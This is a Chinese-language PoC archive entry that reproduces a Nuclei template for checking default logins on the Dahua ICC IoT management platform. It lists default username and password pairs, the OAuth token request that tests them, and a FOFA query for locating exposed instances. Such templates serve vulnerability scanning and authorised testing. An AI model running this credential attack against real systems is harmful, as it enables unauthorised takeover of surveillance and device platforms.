---
title: 'dahua-icc-default-login: Dahua ICC Default Login'
cve: ''
severity: 高危
type: ''
vendor: dahua
product: Dahua ICC
published: '2026-07-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dahua/dahua-icc-default-login.yaml
biupoc_url: https://poc.biu.life/ti/pDavMF_yWHXojqPqwIx-UNp781ZB8rJ0QSiZi-5_izBTDzwskQWSIR9E_RhKu9npD5zYTSst3qM-tiu0bR6p
references:
- https://pentest-tools.com/vulnerabilities-exploits/dahua-icc-default-login_29422
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/28094353401
- https://s4e.io/tools/dahua-icc-default-login-6516
- https://projectdiscovery.io/nuclei
- https://github.com/projectdiscovery/nuclei-templates/blob/main/.new-additions
- https://my-blog-tau-ruby.vercel.app/blog/nuclei-poc-2026-06-26
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/28208751957
- https://github.com/SleepingBag945/dddd/releases
---

# dahua-icc-default-login: Dahua ICC Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pDavMF_yWHXojqPqwIx-UNp781ZB8rJ0QSiZi-5_izBTDzwskQWSIR9E_RhKu9npD5zYTSst3qM-tiu0bR6p) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua ICC
- **收录日期**：2026-07-09
- **PoC 状态**：Public

## 描述

Dahua ICC Intelligent IoT Integrated Management Platform contains default credentials. An attacker can authenticate to the platform using known default username and password combinations and obtain a valid access token.

## PoC

```yaml
id: dahua-icc-default-login

info:
  name: Dahua ICC Default Login
  author: DhiyaneshDk
  severity: high
  description: |
    Dahua ICC Intelligent IoT Integrated Management Platform contains default credentials. An attacker can authenticate to the platform using known default username and password combinations and obtain a valid access token.
  reference:
    - https://www.dahuasecurity.com/
  metadata:
    verified: true
    vendor: dahua
    product: icc
    fofa-query: icon_hash="-1935899595" && body="*客户端会小于800*"
  tags: dahua,icc,default-login

http:
  - raw:
      - |
        POST /evo-apigw/evo-oauth/oauth/token HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&grant_type=password&client_id=web_client&client_secret=web_client&public_key=

    attack: clusterbomb

    payloads:
      username:
        - justForTest
        - system
        - admin

      password:
        - "123456"
        - admin
        - "12345"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success":'
          - '"access_token":'
          - '"token_type":'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 490a0046304402201403513d48aa7ed7ce70d6c03183d2c81b7e24c05212b7fdee6756ecfe758f92022009398fb75df70059f4552ba868c7f460373604f5e040918411c27b36105d21d0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_dahua-icc-default-login-dahua-icc-default-login.yaml`](../../pocs/2026/2026_dahua-icc-default-login-dahua-icc-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dahua/dahua-icc-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/dahua-icc-default-login_29422
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/28094353401
- https://s4e.io/tools/dahua-icc-default-login-6516
- https://projectdiscovery.io/nuclei
- https://github.com/projectdiscovery/nuclei-templates/blob/main/.new-additions
- https://my-blog-tau-ruby.vercel.app/blog/nuclei-poc-2026-06-26
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/28208751957
- https://github.com/SleepingBag945/dddd/releases
